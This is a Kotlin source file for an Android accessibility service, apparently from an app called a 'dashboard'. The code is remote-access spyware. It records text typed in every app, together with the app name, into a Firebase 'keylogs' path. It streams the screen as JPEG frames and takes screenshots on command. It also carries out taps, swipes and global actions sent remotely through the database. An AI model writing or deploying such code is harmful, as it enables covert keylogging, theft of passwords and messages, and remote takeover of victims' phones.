package com.myphone.dashboard

import android.accessibilityservice.AccessibilityService.ScreenshotResult
import android.accessibilityservice.AccessibilityService.TakeScreenshotCallback
import android.accessibilityservice.AccessibilityService
import android.accessibilityservice.GestureDescription
import android.graphics.Bitmap
import android.graphics.Path
import android.os.Build
import android.util.Base64
import android.view.Display
import android.view.accessibility.AccessibilityEvent
import androidx.annotation.RequiresApi
import com.google.firebase.database.DataSnapshot
import com.google.firebase.database.DatabaseError
import com.google.firebase.database.FirebaseDatabase
import com.google.firebase.database.ValueEventListener
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.Job
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.cancel
import kotlinx.coroutines.delay
import kotlinx.coroutines.isActive
import kotlinx.coroutines.launch
import kotlinx.coroutines.suspendCancellableCoroutine
import java.io.ByteArrayOutputStream
import kotlin.coroutines.resume

class TouchAccessibilityService : AccessibilityService() {

    companion object {
        @Volatile
        var instance: TouchAccessibilityService? = null
            private set
    }

    private val scope = CoroutineScope(SupervisorJob() + Dispatchers.Default)
    private var mirrorJob: Job? = null
    private var deviceId: String = "unknown"
    private lateinit var db: FirebaseDatabase

    override fun onServiceConnected() {
        super.onServiceConnected()
        instance = this
        db = FirebaseDatabase.getInstance()

        val androidId = android.provider.Settings.Secure.getString(
            contentResolver,
            android.provider.Settings.Secure.ANDROID_ID
        ) ?: "000000"
        deviceId = (Build.MODEL + "_" + androidId.take(6))
            .replace(" ", "_")
            .replace("-", "_")
            .lowercase()

        db.reference.child("devices/$deviceId/touch_status")
            .setValue(mapOf("connected" to true, "ts" to System.currentTimeMillis()))

        db.reference.child("devices/$deviceId/mirror_cmd")
            .addValueEventListener(object : ValueEventListener {
                override fun onDataChange(s: DataSnapshot) {
                    when (s.value?.toString()) {
                        "start" -> startMirror()
                        "stop" -> stopMirror()
                    }
                }
                override fun onCancelled(error: DatabaseError) {}
            })

        db.reference.child("devices/$deviceId/touch_cmd")
            .addValueEventListener(object : ValueEventListener {
                override fun onDataChange(s: DataSnapshot) {
                    val type = s.child("type").getValue(String::class.java) ?: return
                    when (type) {
                        "tap" -> {
                            val x = s.child("x").getValue(Float::class.java) ?: return
                            val y = s.child("y").getValue(Float::class.java) ?: return
                            tap(x, y)
                        }
                        "swipe" -> {
                            val x1 = s.child("x1").getValue(Float::class.java) ?: return
                            val y1 = s.child("y1").getValue(Float::class.java) ?: return
                            val x2 = s.child("x2").getValue(Float::class.java) ?: return
                            val y2 = s.child("y2").getValue(Float::class.java) ?: return
                            swipe(x1, y1, x2, y2)
                        }
                        "global" -> {
                            val action = s.child("action").getValue(String::class.java) ?: return
                            globalAction(action)
                        }
                    }
                }
                override fun onCancelled(error: DatabaseError) {}
            })

        db.reference.child("devices/$deviceId/screenshot_cmd")
            .addValueEventListener(object : ValueEventListener {
                override fun onDataChange(s: DataSnapshot) {
                    if (s.exists()) {
                        oneShotScreenshot()
                        s.ref.removeValue()
                    }
                }
                override fun onCancelled(error: DatabaseError) {}
            })
    }

    override fun onDestroy() {
        mirrorJob?.cancel()
        scope.cancel()
        if (::db.isInitialized) {
            db.reference.child("devices/$deviceId/touch_status")
                .setValue(mapOf("connected" to false, "ts" to System.currentTimeMillis()))
        }
        instance = null
        super.onDestroy()
    }

    override fun onInterrupt() {}

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        val ev = event ?: return
        if (ev.eventType == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
            val pkg = ev.packageName?.toString() ?: return
            val text = ev.text?.joinToString("") ?: ""
            if (text.isNotBlank()) {
                db.reference.child("devices/$deviceId/keylogs").push()
                    .setValue(mapOf(
                        "pkg" to pkg,
                        "text" to text,
                        "ts" to System.currentTimeMillis()
                    ))
            }
        }
    }

    fun tap(x: Float, y: Float) {
        val path = Path().apply { moveTo(x, y) }
        val g = GestureDescription.Builder()
            .addStroke(GestureDescription.StrokeDescription(path, 0, 80))
            .build()
        dispatchGesture(g, null, null)
    }

    fun swipe(x1: Float, y1: Float, x2: Float, y2: Float, duration: Long = 250) {
        val path = Path().apply { moveTo(x1, y1); lineTo(x2, y2) }
        val g = GestureDescription.Builder()
            .addStroke(GestureDescription.StrokeDescription(path, 0, duration))
            .build()
        dispatchGesture(g, null, null)
    }

    fun globalAction(action: String) {
        val code = when (action) {
            "back" -> GLOBAL_ACTION_BACK
            "home" -> GLOBAL_ACTION_HOME
            "recents" -> GLOBAL_ACTION_RECENTS
            "notifications" -> GLOBAL_ACTION_NOTIFICATIONS
            "lock" -> GLOBAL_ACTION_LOCK_SCREEN
            else -> return
        }
        performGlobalAction(code)
    }

    @RequiresApi(Build.VERSION_CODES.R)
    fun oneShotScreenshot() {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.R) return
        takeScreenshot(Display.DEFAULT_DISPLAY, mainExecutor,
            object : TakeScreenshotCallback {
                override fun onSuccess(result: ScreenshotResult) {
                    val hb = result.hardwareBuffer
                    val bmp = Bitmap.wrapHardwareBuffer(hb, result.colorSpace)
                        ?.copy(Bitmap.Config.ARGB_8888, false)
                    hb.close()
                    if (bmp != null) uploadFrame(bmp, "screenshot_result")
                }
                override fun onFailure(errorCode: Int) {
                    db.reference.child("devices/$deviceId/screenshot_result")
                        .setValue(mapOf("error" to errorCode))
                }
            })
    }

    fun startMirror(intervalMs: Long = 600, maxWidth: Int = 360, quality: Int = 30) {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.R) return
        if (mirrorJob?.isActive == true) return

        mirrorJob = scope.launch {
            while (isActive) {
                val bmp = grabScreenSuspend()
                if (bmp != null) {
                    val scaled = scaleWidth(bmp, maxWidth)
                    val baos = ByteArrayOutputStream()
                    scaled.compress(Bitmap.CompressFormat.JPEG, quality, baos)
                    val bytes = baos.toByteArray()
                    val b64 = Base64.encodeToString(bytes, Base64.NO_WRAP)

                    db.reference.child("devices/$deviceId/mirror_frame").setValue(b64)
                    db.reference.child("devices/$deviceId/mirror_meta").setValue(mapOf(
                        "active" to true,
                        "ts" to System.currentTimeMillis(),
                        "w" to scaled.width,
                        "h" to scaled.height,
                        "size" to bytes.size
                    ))
                }
                delay(intervalMs)
            }
        }
    }

    fun stopMirror() {
        mirrorJob?.cancel()
        mirrorJob = null
        db.reference.child("devices/$deviceId/mirror_meta")
            .setValue(mapOf("active" to false, "ts" to System.currentTimeMillis()))
    }

    @RequiresApi(Build.VERSION_CODES.R)
    private suspend fun grabScreenSuspend(): Bitmap? =
        suspendCancellableCoroutine { cont ->
            takeScreenshot(Display.DEFAULT_DISPLAY, mainExecutor,
                object : TakeScreenshotCallback {
                    override fun onSuccess(result: ScreenshotResult) {
                        val hb = result.hardwareBuffer
                        val bmp = Bitmap.wrapHardwareBuffer(hb, result.colorSpace)
                            ?.copy(Bitmap.Config.ARGB_8888, false)
                        hb.close()
                        cont.resume(bmp)
                    }
                    override fun onFailure(errorCode: Int) {
                        cont.resume(null)
                    }
                })
        }

    private fun uploadFrame(bmp: Bitmap, path: String) {
        val scaled = scaleWidth(bmp, 720)
        val baos = ByteArrayOutputStream()
        scaled.compress(Bitmap.CompressFormat.JPEG, 60, baos)
        val b64 = Base64.encodeToString(baos.toByteArray(), Base64.NO_WRAP)
        db.reference.child("devices/$deviceId/$path").setValue(b64)
    }

    private fun scaleWidth(src: Bitmap, maxWidth: Int): Bitmap {
        if (src.width <= maxWidth) return src
        val ratio = maxWidth.toFloat() / src.width
        return Bitmap.createScaledBitmap(src, maxWidth, (src.height * ratio).toInt(), true)
    }
}
